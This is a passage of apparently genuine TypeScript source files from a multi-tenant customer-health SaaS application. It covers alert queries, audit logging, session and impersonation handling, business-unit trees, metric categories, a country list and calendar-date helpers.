const ALERT_SELECT = `SELECT al.*, a.name account_name, a.owner_id, o.name owner_name, a.bu_id, b.name bu_name,
    ua.name acknowledged_name, ur.name resolved_name, us.name suppressed_name
  FROM alerts al
  JOIN accounts a ON a.id = al.account_id AND a.tenant_id = al.tenant_id
  LEFT JOIN users o ON o.id = a.owner_id LEFT JOIN business_units b ON b.id = a.bu_id
  LEFT JOIN users ua ON ua.id = al.acknowledged_by LEFT JOIN users ur ON ur.id = al.resolved_by LEFT JOIN users us ON us.id = al.suppressed_by`;

/** status filter values: active (open + acknowledged, the default), open, acknowledged, resolved, suppressed, all */
export function alertStatusSet(p: string | undefined): string[] | null {
  if (!p || p === "active") return ACTIVE_STATUSES;
  if (p === "all") return null;
  return ["open", "acknowledged", "resolved", "suppressed"].includes(p) ? [p] : ACTIVE_STATUSES;
}

/** Alerts on accounts the user can see (same visibility as the Accounts list), newest and worst first. */
export function scopedAlerts(ctx: TenantCtx, f: AlertFilters = {}, limit = 500): AlertRow[] {
  const s = accountScope(ctx);
  const where = [s.where, "al.tenant_id = ?"];
  const params: (string | number)[] = [...s.params, ctx.tenant.id];
  const st = alertStatusSet(f.status);
  if (st) { where.push(`al.status IN (${st.map(() => "?").join(",")})`); params.push(...st); }
  const sev = severityFromParam(f.severity);
  if (sev) { where.push("al.severity = ?"); params.push(sev); }
  if (f.owner === "none") where.push("a.owner_id IS NULL");
  else if (f.owner && Number(f.owner)) { where.push("a.owner_id = ?"); params.push(Number(f.owner)); }
  if (f.bu === "none") where.push("a.bu_id IS NULL");
  else if (f.bu && Number(f.bu)) { const b = buSubtreeSql("a.bu_id", ctx.tenant.id, Number(f.bu)); where.push(b.sql); params.push(...b.params); }
  if (f.category === "none") where.push("al.category IS NULL");
  else if (isMetricCategory(f.category)) { where.push("al.category = ?"); params.push(f.category); }
  if (f.kind === "rule" || f.kind === "score_drop") { where.push("al.kind = ?"); params.push(f.kind); }
  if (f.account) { where.push("al.account_id = ?"); params.push(f.account); }
  return db().prepare(
    `${ALERT_SELECT} WHERE ${where.join(" AND ")}
     ORDER BY CASE al.status WHEN 'open' THEN 0 WHEN 'acknowledged' THEN 1 WHEN 'suppressed' THEN 2 ELSE 3 END,
              CASE al.severity WHEN 'red' THEN 0 WHEN 'yellow' THEN 1 ELSE 2 END, al.opened_at DESC, al.id DESC
     LIMIT ${Math.max(1, Math.min(5000, Math.floor(limit)))}`
  ).all(...params) as AlertRow[];
}

/** Open + acknowledged alerts on accounts the user can see, by severity (optionally only these accounts). */
export function activeAlertCounts(ctx: TenantCtx, onlyAccounts?: Set<number>) {
  const s = accountScope(ctx);
  const rows = db().prepare(
    `SELECT al.account_id, al.severity FROM alerts al JOIN accounts a ON a.id = al.account_id
     WHERE ${s.where} AND al.tenant_id = ? AND al.status IN ('open','acknowledged')`
  ).all(...s.params, ctx.tenant.id) as { account_id: number; severity: AlertSeverity }[];
  const out = { red: 0, yellow: 0, info: 0, total: 0 };
  for (const r of rows) { if (onlyAccounts && !onlyAccounts.has(r.account_id)) continue; out[r.severity]++; out.total++; }
  return out;
}
```

### lib/audit.ts

32 lines

```ts
import "server-only";
import { db } from "./db";
import type { Ctx } from "./auth";

/**
 * Platform-scope entries: Super Admin actions in the Platform Console.
 * Company-scope entries: actions inside a tenant workspace. When a Super Admin acts
 * while inspecting a tenant, the row is flagged via_impersonation and also appears in
 * the Platform Audit Log.
 */
export function audit(
  ctx: Ctx,
  scope: "platform" | "company",
  action: string,
  details: string | Record<string, unknown> = "",
  opts: { tenantId?: number | null; accountId?: number | null } = {}
) {
  const tenantId = opts.tenantId !== undefined ? opts.tenantId : ctx.tenant?.id ?? null;
  db().prepare(
    `INSERT INTO audit_log (scope, tenant_id, account_id, actor_id, actor_email, via_impersonation, action, details)
     VALUES (?, ?, ?, ?, ?, ?, ?, ?)`
  ).run(
    scope,
    tenantId,
    opts.accountId ?? null,
    ctx.user.id,
    ctx.user.email,
    scope === "company" && ctx.impersonating ? 1 : 0,
    action,
    typeof details === "string" ? details : JSON.stringify(details)
  );
}
```

### lib/auth.ts

202 lines

```ts
import "server-only";
import { cookies } from "next/headers";
import { redirect } from "next/navigation";
import crypto from "node:crypto";
import bcrypt from "bcryptjs";
import { BCRYPT_COST, db, PUBLISHED_PASSWORDS } from "./db";
import {
  LOGIN_PATH, SESSION_COOKIE, SESSION_EXPIRED_PATH, SESSION_MARKER_COOKIE, SESSION_TTL_SECONDS,
  markerCookieOptions, sessionCookieOptions,
} from "./session-config";
import { isStrongPassword } from "./password-policy";
import { ensureDailyRenewalCountdown } from "./renewal-sync";
import { ensureFreshScores } from "./scoring";
import type { Tenant, User } from "./types";

/** NULL = fully signed in; otherwise the step the user must finish before anything else works. */
export type SessionStage = "password" | "mfa" | null;

interface SessionRow {
  token: string;
  user_id: number;
  impersonate_tenant_id: number | null;
  expires_at: string;
  last_activity: string | null;
  stage: SessionStage;
}

/** Where a session in each stage is sent. */
export const STAGE_PATH = { password: "/set-password", mfa: "/mfa" } as const;

function expiryFrom(now: number) {
  return new Date(now + SESSION_TTL_SECONDS * 1000).toISOString();
}

export async function createSession(userId: number, stage: SessionStage = null) {
  const token = crypto.randomBytes(32).toString("hex");
  const now = Date.now();
  // opportunistic cleanup of lapsed sessions
  db().prepare("DELETE FROM sessions WHERE expires_at < ?").run(new Date(now).toISOString());
  db().prepare("INSERT INTO sessions (token, user_id, expires_at, last_activity, stage) VALUES (?, ?, ?, ?, ?)")
    .run(token, userId, expiryFrom(now), new Date(now).toISOString(), stage);
  const jar = await cookies();
  jar.set(SESSION_COOKIE, token, sessionCookieOptions());
  jar.set(SESSION_MARKER_COOKIE, "1", markerCookieOptions());
}

export async function destroySession() {
  const jar = await cookies();
  const token = jar.get(SESSION_COOKIE)?.value;
  if (token) db().prepare("DELETE FROM sessions WHERE token = ?").run(token);
  jar.delete(SESSION_COOKIE);
  jar.delete(SESSION_MARKER_COOKIE);
}

/** Deletes the server-side session row (and with it any impersonation state). */
export function invalidateSessionToken(token: string | undefined) {
  if (token) db().prepare("DELETE FROM sessions WHERE token = ?").run(token);
}

export function verifyPassword(user: User, password: string) {
  return bcrypt.compareSync(password, user.password_hash);
}
export function hashPassword(pw: string) {
  return bcrypt.hashSync(pw, BCRYPT_COST);
}
/** True for a password that was ever published in docs or seed scripts (never allowed again). */
export function isPublishedPassword(pw: string) {
  return PUBLISHED_PASSWORDS.includes(pw);
}
/** Generated temporary passwords always satisfy the password policy (upper, number, special, 13 chars). */
export function tempPassword() {
  const pw = "Tmp-" + crypto.randomBytes(5).toString("base64url") + "9!";
  if (!isStrongPassword(pw)) throw new Error("Generated password violates the password policy");
  return pw;
}

export interface Ctx {
  user: User;
  token: string;
  isSuper: boolean;
  /** effective tenant (own tenant, or the one a super admin is inspecting) */
  tenant: Tenant | null;
  impersonating: boolean;
  /** company-admin powers inside the effective tenant */
  isAdmin: boolean;
  /** ISO time of this request's activity (sliding window start) */
  lastActivity: string;
  /** ISO time the session lapses without further activity */
  expiresAt: string;
}

/** The live session row and its user for the request's cookie, sliding the 10-minute window. Any stage. */
async function liveSession(): Promise<{ s: SessionRow; user: User; lastActivity: string; expiresAt: string } | null> {
  const jar = await cookies();
  const token = jar.get(SESSION_COOKIE)?.value;
  if (!token) return null;
  const s = db().prepare("SELECT * FROM sessions WHERE token = ?").get(token) as SessionRow | undefined;
  if (!s) return null;
  const now = Date.now();
  const last = Date.parse(s.last_activity ?? "") || 0;
  if (Date.parse(s.expires_at) <= now || now - last > SESSION_TTL_SECONDS * 1000) {
    invalidateSessionToken(token); // inactive > 10 min: kill it, impersonation included
    return null;
  }
  const user = db().prepare("SELECT * FROM users WHERE id = ?").get(s.user_id) as User | undefined;
  if (!user || user.status !== "active") return null;
  // slide the 10-minute window (the cookie maxAge is slid in proxy.ts)
  const lastActivity = new Date(now).toISOString();
  const expiresAt = expiryFrom(now);
  db().prepare("UPDATE sessions SET last_activity = ?, expires_at = ? WHERE token = ?").run(lastActivity, expiresAt, token);
  return { s, user, lastActivity, expiresAt };
}

/**
 * A signed-in session that still has a step to finish (new password, Super Admin code).
 * Only the pages and actions for that step use it; everything else treats the user as signed out.
 */
export async function getPendingSession(stage: Exclude<SessionStage, null>): Promise<{ token: string; user: User } | null> {
  const live = await liveSession();
  if (!live || live.s.stage !== stage) return null;
  return { token: live.s.token, user: live.user };
}

/** Moves a staged session on to the next step (or to fully signed in with null). */
export function setSessionStage(token: string, stage: SessionStage) {
  db().prepare("UPDATE sessions SET stage = ? WHERE token = ?").run(stage, token);
}

export async function getCtx(): Promise<Ctx | null> {
  const live = await liveSession();
  if (!live || live.s.stage) return null; // half-way through sign-in: no access to anything yet
  const { s, user, lastActivity, expiresAt } = live;
  const token = s.token;
  const isSuper = !!user.is_super_admin;
  let tenant: Tenant | null = null;
  let impersonating = false;
  if (isSuper && s.impersonate_tenant_id) {
    tenant = db().prepare("SELECT * FROM tenants WHERE id = ?").get(s.impersonate_tenant_id) as Tenant | null;
    impersonating = !!tenant;
  } else if (user.tenant_id) {
    tenant = db().prepare("SELECT * FROM tenants WHERE id = ?").get(user.tenant_id) as Tenant | null;
    if (!tenant || tenant.status !== "active") return null; // suspended tenants are locked out
  }
  if (tenant) ensureDailyRenewalCountdown(tenant.id); // first request of the India day counts renewals down
  if (tenant) await ensureFreshScores(tenant.id); // daily (and after a scoring change): rescore, re-check alerts
  return {
    user, token, isSuper, tenant, impersonating,
    isAdmin: impersonating || (!isSuper && !!user.is_company_admin),
    lastActivity, expiresAt,
  };
}

/**
 * Sends an unauthenticated request to the right place: a user who had a session (cookie or
 * sign-in marker still present) goes through /session-expired, which clears cookies and the
 * server-side session, then lands on /login?reason=session_expired. Anyone else gets /login.
 */
export async function redirectToLogin(): Promise<never> {
  const jar = await cookies();
  if (jar.get(SESSION_COOKIE) || jar.get(SESSION_MARKER_COOKIE)) redirect(SESSION_EXPIRED_PATH);
  redirect(LOGIN_PATH);
}

export async function requireCtx(): Promise<Ctx> {
  const ctx = await getCtx();
  if (!ctx) {
    // half-way through sign-in: finish that step instead of being treated as signed out
    const jar = await cookies();
    const token = jar.get(SESSION_COOKIE)?.value;
    const row = token ? (db().prepare("SELECT stage FROM sessions WHERE token = ?").get(token) as { stage: SessionStage } | undefined) : undefined;
    if (row?.stage) redirect(STAGE_PATH[row.stage]);
    return redirectToLogin();
  }
  return ctx;
}

export async function requireSuper(): Promise<Ctx> {
  const ctx = await requireCtx();
  if (!ctx.isSuper) redirect("/w");
  return ctx;
}

export type TenantCtx = Ctx & { tenant: Tenant };

export async function requireTenant(): Promise<TenantCtx> {
  const ctx = await requireCtx();
  if (!ctx.tenant) {
    if (ctx.isSuper) redirect("/platform");
    return redirectToLogin();
  }
  return ctx as TenantCtx;
}

export async function requireTenantAdmin(): Promise<TenantCtx> {
  const ctx = await requireTenant();
  if (!ctx.isAdmin) redirect("/w");
  return ctx;
}

export function setImpersonation(token: string, tenantId: number | null) {
  db().prepare("UPDATE sessions SET impersonate_tenant_id = ? WHERE token = ?").run(tenantId, token);
}
```

### lib/avatars.ts

26 lines

```ts
/** Shared by client and server. */

export const PRESET_AVATARS = [
  { url: "/avatars/preset-male-1.svg", label: "Male avatar 1", group: "Male" },
  { url: "/avatars/preset-male-2.svg", label: "Male avatar 2", group: "Male" },
  { url: "/avatars/preset-male-3.svg", label: "Male avatar 3", group: "Male" },
  { url: "/avatars/preset-female-1.svg", label: "Female avatar 1", group: "Female" },
  { url: "/avatars/preset-female-2.svg", label: "Female avatar 2", group: "Female" },
  { url: "/avatars/preset-female-3.svg", label: "Female avatar 3", group: "Female" },
] as const;

export const AVATAR_MAX_BYTES = 2 * 1024 * 1024;
export const AVATAR_TYPES = ["image/jpeg", "image/png", "image/webp"] as const;
export const UPLOAD_PREFIX = "/uploads/avatars/";
export const UPLOAD_FILE_RE = /^u\d+-[a-f0-9]{16}\.(jpg|png|webp)$/;

export function isPresetAvatar(url: string | null | undefined): boolean {
  return !!url && PRESET_AVATARS.some((p) => p.url === url);
}

export function initials(name: string): string {
  const parts = name.trim().split(/\s+/).filter(Boolean);
  return ((parts[0]?.[0] ?? "?") + (parts.length > 1 ? parts[parts.length - 1][0] : "")).toUpperCase();
}

export const GENDERS = ["Male", "Female", "Non-binary", "Prefer not to say"] as const;
```

### lib/bu.ts

68 lines

```ts
import "server-only";
import { db } from "./db";

export interface BuRow { id: number; name: string; parent_bu_id: number | null; country: string | null; industry_sector: string | null }
export interface BuNode extends BuRow {
  depth: number;
  /** indented name for <option> lists */
  label: string;
  /** ids of every ancestor, root first */
  path: number[];
  /** own country, or the nearest ancestor's */
  effective_country: string | null;
}

/** All units of a tenant in depth-first tree order (siblings alphabetical). Orphans/cycles fall back to roots. */
export function buTree(tenantId: number): BuNode[] {
  const rows = db().prepare(
    "SELECT id, name, parent_bu_id, country, industry_sector FROM business_units WHERE tenant_id = ? ORDER BY name COLLATE NOCASE"
  ).all(tenantId) as BuRow[];
  const ids = new Set(rows.map((r) => r.id));
  const kids = new Map<number | null, BuRow[]>();
  for (const r of rows) {
    const p = r.parent_bu_id != null && ids.has(r.parent_bu_id) && r.parent_bu_id !== r.id ? r.parent_bu_id : null;
    kids.set(p, [...(kids.get(p) ?? []), r]);
  }
  const out: BuNode[] = [];
  const seen = new Set<number>();
  const walk = (parent: number | null, depth: number, path: number[], inherited: string | null) => {
    for (const r of kids.get(parent) ?? []) {
      if (seen.has(r.id)) continue;
      seen.add(r.id);
      const effective_country = r.country ?? inherited;
      out.push({ ...r, depth, path, effective_country, label: `${depth ? "  ".repeat(depth) + "└ " : ""}${r.name}` });
      walk(r.id, depth + 1, [...path, r.id], effective_country);
    }
  };
  walk(null, 0, [], null);
  // defensive: anything unreachable (a cycle written by hand in the DB) is listed as a root
  for (const r of rows) if (!seen.has(r.id)) { seen.add(r.id); out.push({ ...r, depth: 0, path: [], effective_country: r.country, label: r.name }); walk(r.id, 1, [r.id], r.country); }
  return out;
}

/** The unit plus all of its descendants (tenant-bound). */
export function buDescendantIds(tenantId: number, buId: number): number[] {
  return (db().prepare(
    `WITH RECURSIVE d(id) AS (
       SELECT id FROM business_units WHERE id = ? AND tenant_id = ?
       UNION SELECT b.id FROM business_units b JOIN d ON b.parent_bu_id = d.id WHERE b.tenant_id = ?
     ) SELECT id FROM d`
  ).all(buId, tenantId, tenantId) as { id: number }[]).map((r) => r.id);
}

/** SQL fragment: "<col> IN (unit + descendants)" with its params. */
export function buSubtreeSql(col: string, tenantId: number, buId: number): { sql: string; params: number[] } {
  return {
    sql: `${col} IN (WITH RECURSIVE d(id) AS (
            SELECT id FROM business_units WHERE id = ? AND tenant_id = ?
            UNION SELECT b.id FROM business_units b JOIN d ON b.parent_bu_id = d.id WHERE b.tenant_id = ?
          ) SELECT id FROM d)`,
    params: [buId, tenantId, tenantId],
  };
}

/** True if making `parentId` the parent of `buId` would create a loop (a unit cannot be its own ancestor). */
export function buWouldCycle(tenantId: number, buId: number, parentId: number | null): boolean {
  if (parentId == null) return false;
  return buDescendantIds(tenantId, buId).includes(parentId);
}
```

### lib/categories.ts

36 lines

```ts
// Shared (client + server): metric categories and the category of a health rule.
import type { ConditionNode } from "./types";

/** Every metric belongs to one category; rules take theirs from the metrics they test. */
export const METRIC_CATEGORIES = ["adoption", "operational", "engagement", "sentiment", "commercial", "other"] as const;
export type MetricCategory = (typeof METRIC_CATEGORIES)[number];

export const CATEGORY_LABEL: Record<MetricCategory, string> = {
  adoption: "Adoption", operational: "Operational", engagement: "Engagement", sentiment: "Sentiment", commercial: "Commercial", other: "Other",
};

export function isMetricCategory(v: unknown): v is MetricCategory {
  return typeof v === "string" && (METRIC_CATEGORIES as readonly string[]).includes(v);
}

export function categoryLabel(c: string | null | undefined): string {
  return isMetricCategory(c) ? CATEGORY_LABEL[c] : CATEGORY_LABEL.other;
}

/**
 * A rule's category: the category of the metrics in its condition, the most frequent one (each condition
 * line counts once); on a tie, the category of the first metric in the condition. No metrics: "other".
 */
export function ruleCategory(node: ConditionNode, metrics: Map<number, { category?: string | null }>): MetricCategory {
  const order: MetricCategory[] = [];
  const walk = (n: ConditionNode) => {
    if (n.type === "group") n.children.forEach(walk);
    else { const c = metrics.get(n.metricId)?.category; order.push(isMetricCategory(c) ? c : "other"); }
  };
  walk(node);
  if (!order.length) return "other";
  const count = new Map<MetricCategory, number>();
  order.forEach((c) => count.set(c, (count.get(c) ?? 0) + 1));
  const top = Math.max(...count.values());
  return order.find((c) => count.get(c) === top)!;
}
```

### lib/constants.ts

4 lines

```ts
export const PLAN_TIERS = ["Starter", "Growth", "Enterprise"];

/** OBS-0008: why a user is being deleted ("Other" needs a free-text reason). */
export const USER_DELETE_REASONS = ["Promotion", "Transfer", "Assigned a different project", "Employee exit", "Leave", "Other"] as const;
```

### lib/countries.ts

115 lines

```ts
/**
 * Static ISO-3166-1 country list (common English short names + alpha-2 codes), alphabetical.
 * Bundled with the app: no network calls. Stored values are the `name` strings.
 */
export interface Country { code: string; name: string }

export const COUNTRIES: readonly Country[] = [
  { code: "AF", name: "Afghanistan" }, { code: "AX", name: "Åland Islands" }, { code: "AL", name: "Albania" },
  { code: "DZ", name: "Algeria" }, { code: "AS", name: "American Samoa" }, { code: "AD", name: "Andorra" },
  { code: "AO", name: "Angola" }, { code: "AI", name: "Anguilla" }, { code: "AQ", name: "Antarctica" },
  { code: "AG", name: "Antigua and Barbuda" }, { code: "AR", name: "Argentina" }, { code: "AM", name: "Armenia" },
  { code: "AW", name: "Aruba" }, { code: "AU", name: "Australia" }, { code: "AT", name: "Austria" },
  { code: "AZ", name: "Azerbaijan" }, { code: "BS", name: "Bahamas" }, { code: "BH", name: "Bahrain" },
  { code: "BD", name: "Bangladesh" }, { code: "BB", name: "Barbados" }, { code: "BY", name: "Belarus" },
  { code: "BE", name: "Belgium" }, { code: "BZ", name: "Belize" }, { code: "BJ", name: "Benin" },
  { code: "BM", name: "Bermuda" }, { code: "BT", name: "Bhutan" }, { code: "BO", name: "Bolivia" },
  { code: "BQ", name: "Bonaire, Sint Eustatius and Saba" }, { code: "BA", name: "Bosnia and Herzegovina" },
  { code: "BW", name: "Botswana" }, { code: "BV", name: "Bouvet Island" }, { code: "BR", name: "Brazil" },
  { code: "IO", name: "British Indian Ocean Territory" }, { code: "BN", name: "Brunei Darussalam" },
  { code: "BG", name: "Bulgaria" }, { code: "BF", name: "Burkina Faso" }, { code: "BI", name: "Burundi" },
  { code: "CV", name: "Cabo Verde" }, { code: "KH", name: "Cambodia" }, { code: "CM", name: "Cameroon" },
  { code: "CA", name: "Canada" }, { code: "KY", name: "Cayman Islands" }, { code: "CF", name: "Central African Republic" },
  { code: "TD", name: "Chad" }, { code: "CL", name: "Chile" }, { code: "CN", name: "China" },
  { code: "CX", name: "Christmas Island" }, { code: "CC", name: "Cocos (Keeling) Islands" }, { code: "CO", name: "Colombia" },
  { code: "KM", name: "Comoros" }, { code: "CG", name: "Congo" }, { code: "CD", name: "Congo (Democratic Republic)" },
  { code: "CK", name: "Cook Islands" }, { code: "CR", name: "Costa Rica" }, { code: "CI", name: "Côte d'Ivoire" },
  { code: "HR", name: "Croatia" }, { code: "CU", name: "Cuba" }, { code: "CW", name: "Curaçao" },
  { code: "CY", name: "Cyprus" }, { code: "CZ", name: "Czechia" }, { code: "DK", name: "Denmark" },
  { code: "DJ", name: "Djibouti" }, { code: "DM", name: "Dominica" }, { code: "DO", name: "Dominican Republic" },
  { code: "EC", name: "Ecuador" }, { code: "EG", name: "Egypt" }, { code: "SV", name: "El Salvador" },
  { code: "GQ", name: "Equatorial Guinea" }, { code: "ER", name: "Eritrea" }, { code: "EE", name: "Estonia" },
  { code: "SZ", name: "Eswatini" }, { code: "ET", name: "Ethiopia" }, { code: "FK", name: "Falkland Islands" },
  { code: "FO", name: "Faroe Islands" }, { code: "FJ", name: "Fiji" }, { code: "FI", name: "Finland" },
  { code: "FR", name: "France" }, { code: "GF", name: "French Guiana" }, { code: "PF", name: "French Polynesia" },
  { code: "TF", name: "French Southern Territories" }, { code: "GA", name: "Gabon" }, { code: "GM", name: "Gambia" },
  { code: "GE", name: "Georgia" }, { code: "DE", name: "Germany" }, { code: "GH", name: "Ghana" },
  { code: "GI", name: "Gibraltar" }, { code: "GR", name: "Greece" }, { code: "GL", name: "Greenland" },
  { code: "GD", name: "Grenada" }, { code: "GP", name: "Guadeloupe" }, { code: "GU", name: "Guam" },
  { code: "GT", name: "Guatemala" }, { code: "GG", name: "Guernsey" }, { code: "GN", name: "Guinea" },
  { code: "GW", name: "Guinea-Bissau" }, { code: "GY", name: "Guyana" }, { code: "HT", name: "Haiti" },
  { code: "HM", name: "Heard Island and McDonald Islands" }, { code: "VA", name: "Holy See" }, { code: "HN", name: "Honduras" },
  { code: "HK", name: "Hong Kong" }, { code: "HU", name: "Hungary" }, { code: "IS", name: "Iceland" },
  { code: "IN", name: "India" }, { code: "ID", name: "Indonesia" }, { code: "IR", name: "Iran" },
  { code: "IQ", name: "Iraq" }, { code: "IE", name: "Ireland" }, { code: "IM", name: "Isle of Man" },
  { code: "IL", name: "Israel" }, { code: "IT", name: "Italy" }, { code: "JM", name: "Jamaica" },
  { code: "JP", name: "Japan" }, { code: "JE", name: "Jersey" }, { code: "JO", name: "Jordan" },
  { code: "KZ", name: "Kazakhstan" }, { code: "KE", name: "Kenya" }, { code: "KI", name: "Kiribati" },
  { code: "KP", name: "Korea (Democratic People's Republic)" }, { code: "KR", name: "Korea (Republic)" },
  { code: "KW", name: "Kuwait" }, { code: "KG", name: "Kyrgyzstan" }, { code: "LA", name: "Lao People's Democratic Republic" },
  { code: "LV", name: "Latvia" }, { code: "LB", name: "Lebanon" }, { code: "LS", name: "Lesotho" },
  { code: "LR", name: "Liberia" }, { code: "LY", name: "Libya" }, { code: "LI", name: "Liechtenstein" },
  { code: "LT", name: "Lithuania" }, { code: "LU", name: "Luxembourg" }, { code: "MO", name: "Macao" },
  { code: "MG", name: "Madagascar" }, { code: "MW", name: "Malawi" }, { code: "MY", name: "Malaysia" },
  { code: "MV", name: "Maldives" }, { code: "ML", name: "Mali" }, { code: "MT", name: "Malta" },
  { code: "MH", name: "Marshall Islands" }, { code: "MQ", name: "Martinique" }, { code: "MR", name: "Mauritania" },
  { code: "MU", name: "Mauritius" }, { code: "YT", name: "Mayotte" }, { code: "MX", name: "Mexico" },
  { code: "FM", name: "Micronesia" }, { code: "MD", name: "Moldova" }, { code: "MC", name: "Monaco" },
  { code: "MN", name: "Mongolia" }, { code: "ME", name: "Montenegro" }, { code: "MS", name: "Montserrat" },
  { code: "MA", name: "Morocco" }, { code: "MZ", name: "Mozambique" }, { code: "MM", name: "Myanmar" },
  { code: "NA", name: "Namibia" }, { code: "NR", name: "Nauru" }, { code: "NP", name: "Nepal" },
  { code: "NL", name: "Netherlands" }, { code: "NC", name: "New Caledonia" }, { code: "NZ", name: "New Zealand" },
  { code: "NI", name: "Nicaragua" }, { code: "NE", name: "Niger" }, { code: "NG", name: "Nigeria" },
  { code: "NU", name: "Niue" }, { code: "NF", name: "Norfolk Island" }, { code: "MK", name: "North Macedonia" },
  { code: "MP", name: "Northern Mariana Islands" }, { code: "NO", name: "Norway" }, { code: "OM", name: "Oman" },
  { code: "PK", name: "Pakistan" }, { code: "PW", name: "Palau" }, { code: "PS", name: "Palestine, State of" },
  { code: "PA", name: "Panama" }, { code: "PG", name: "Papua New Guinea" }, { code: "PY", name: "Paraguay" },
  { code: "PE", name: "Peru" }, { code: "PH", name: "Philippines" }, { code: "PN", name: "Pitcairn" },
  { code: "PL", name: "Poland" }, { code: "PT", name: "Portugal" }, { code: "PR", name: "Puerto Rico" },
  { code: "QA", name: "Qatar" }, { code: "RE", name: "Réunion" }, { code: "RO", name: "Romania" },
  { code: "RU", name: "Russian Federation" }, { code: "RW", name: "Rwanda" }, { code: "BL", name: "Saint Barthélemy" },
  { code: "SH", name: "Saint Helena, Ascension and Tristan da Cunha" }, { code: "KN", name: "Saint Kitts and Nevis" },
  { code: "LC", name: "Saint Lucia" }, { code: "MF", name: "Saint Martin (French part)" },
  { code: "PM", name: "Saint Pierre and Miquelon" }, { code: "VC", name: "Saint Vincent and the Grenadines" },
  { code: "WS", name: "Samoa" }, { code: "SM", name: "San Marino" }, { code: "ST", name: "Sao Tome and Principe" },
  { code: "SA", name: "Saudi Arabia" }, { code: "SN", name: "Senegal" }, { code: "RS", name: "Serbia" },
  { code: "SC", name: "Seychelles" }, { code: "SL", name: "Sierra Leone" }, { code: "SG", name: "Singapore" },
  { code: "SX", name: "Sint Maarten (Dutch part)" }, { code: "SK", name: "Slovakia" }, { code: "SI", name: "Slovenia" },
  { code: "SB", name: "Solomon Islands" }, { code: "SO", name: "Somalia" }, { code: "ZA", name: "South Africa" },
  { code: "GS", name: "South Georgia and the South Sandwich Islands" }, { code: "SS", name: "South Sudan" },
  { code: "ES", name: "Spain" }, { code: "LK", name: "Sri Lanka" }, { code: "SD", name: "Sudan" },
  { code: "SR", name: "Suriname" }, { code: "SJ", name: "Svalbard and Jan Mayen" }, { code: "SE", name: "Sweden" },
  { code: "CH", name: "Switzerland" }, { code: "SY", name: "Syrian Arab Republic" }, { code: "TW", name: "Taiwan" },
  { code: "TJ", name: "Tajikistan" }, { code: "TZ", name: "Tanzania" }, { code: "TH", name: "Thailand" },
  { code: "TL", name: "Timor-Leste" }, { code: "TG", name: "Togo" }, { code: "TK", name: "Tokelau" },
  { code: "TO", name: "Tonga" }, { code: "TT", name: "Trinidad and Tobago" }, { code: "TN", name: "Tunisia" },
  { code: "TR", name: "Türkiye" }, { code: "TM", name: "Turkmenistan" }, { code: "TC", name: "Turks and Caicos Islands" },
  { code: "TV", name: "Tuvalu" }, { code: "UG", name: "Uganda" }, { code: "UA", name: "Ukraine" },
  { code: "AE", name: "United Arab Emirates" }, { code: "GB", name: "United Kingdom" }, { code: "US", name: "United States" },
  { code: "UM", name: "United States Minor Outlying Islands" }, { code: "UY", name: "Uruguay" }, { code: "UZ", name: "Uzbekistan" },
  { code: "VU", name: "Vanuatu" }, { code: "VE", name: "Venezuela" }, { code: "VN", name: "Viet Nam" },
  { code: "VG", name: "Virgin Islands (British)" }, { code: "VI", name: "Virgin Islands (U.S.)" },
  { code: "WF", name: "Wallis and Futuna" }, { code: "EH", name: "Western Sahara" }, { code: "YE", name: "Yemen" },
  { code: "ZM", name: "Zambia" }, { code: "ZW", name: "Zimbabwe" },
];

/** Frequent go-to-market markets, shown first in dropdowns (the full list follows). */
export const COMMON_COUNTRY_CODES = ["US", "IN", "GB", "DE", "CA", "AU", "SG", "AE", "FR", "JP", "NL", "BR"] as const;

const BY_NAME = new Map(COUNTRIES.map((c) => [c.name.toLowerCase(), c]));
const BY_CODE = new Map(COUNTRIES.map((c) => [c.code, c]));

export const COMMON_COUNTRIES: Country[] = COMMON_COUNTRY_CODES.map((c) => BY_CODE.get(c)!);

/** Canonical name for a stored/submitted value, or null when it is not on the list. Accepts names, codes and "UAE"/"USA"/"UK". */
export function normalizeCountry(v: string | null | undefined): string | null {
  const s = (v ?? "").trim();
  if (!s) return null;
  const alias: Record<string, string> = { uae: "AE", usa: "US", uk: "GB", "great britain": "GB", "south korea": "KR" };
  const hit = BY_NAME.get(s.toLowerCase()) ?? BY_CODE.get(s.toUpperCase()) ?? BY_CODE.get(alias[s.toLowerCase()] ?? "");
  return hit?.name ?? null;
}

export function countryCode(name: string | null | undefined): string | null {
  return name ? BY_NAME.get(name.toLowerCase())?.code ?? null : null;
}
```

### lib/dates.ts

97 lines

```ts
// Shared (client + server) calendar-date rules (H5 and the IST renewal-date fix).
//
// A renewal date is a calendar date ("31 March 2027"), not a moment in time. It is stored as the text
// YYYY-MM-DD and is never passed through a JavaScript Date in local time: in India (UTC+5:30) local
// midnight is 18:30 the previous day in UTC, which is how dates used to be saved a day early.
// "Today" is the calendar date in the company's time zone, so days-to-renewal ticks over at midnight IST.

/** Time zone that decides what "today" is. All current customers are in India. */
export const APP_TIME_ZONE = "Asia/Kolkata";

const ISO = /^(\d{4})-(\d{2})-(\d{2})$/;

/** Today's calendar date (YYYY-MM-DD) in the given time zone. */
export function todayIn(timeZone: string = APP_TIME_ZONE, now: Date = new Date()): string {
  // en-CA formats as YYYY-MM-DD
  return new Intl.DateTimeFormat("en-CA", { timeZone, year: "numeric", month: "2-digit", day: "2-digit" }).format(now);
}

const toUtc = (iso: string) => { const m = ISO.exec(iso)!; return Date.UTC(+m[1], +m[2] - 1, +m[3]); };
const fromUtc = (ms: number) => new Date(ms).toISOString().slice(0, 10);

/** Calendar arithmetic on YYYY-MM-DD dates (no time zone involved). */
export function addDays(iso: string, days: number): string {
  return fromUtc(toUtc(iso) + days * 864e5);
}
export function daysBetween(fromIso: string, toIso: string): number {
  return Math.round((toUtc(toIso) - toUtc(fromIso)) / 864e5);
}

function validYmd(y: number, m: number, d: number): string | null {
  if (y < 1900 || y > 2100 || m < 1 || m > 12 || d < 1 || d > 31) return null;
  const dt = new Date(Date.UTC(y, m - 1, d));
  if (dt.getUTCFullYear() !== y || dt.getUTCMonth() !== m - 1 || dt.getUTCDate() !== d) return null; // e.g. 30 February
  return `${y}-${String(m).padStart(2, "0")}-${String(d).padStart(2, "0")}`;
}

/** Excel stores dates as a day count from 1899-12-30 (the 1900 leap-year bug is built into that base). */
export function excelSerialToIso(serial: number): string | null {
  if (!Number.isFinite(serial) || serial < 1 || serial > 2958465) return null;
  return fromUtc(Date.UTC(1899, 11, 30) + Math.floor(serial) * 864e5);
}

const MONTHS = ["jan", "feb", "mar", "apr", "may", "jun", "jul", "aug", "sep", "oct", "nov", "dec"];

export type DateOrder = "dmy" | "mdy";
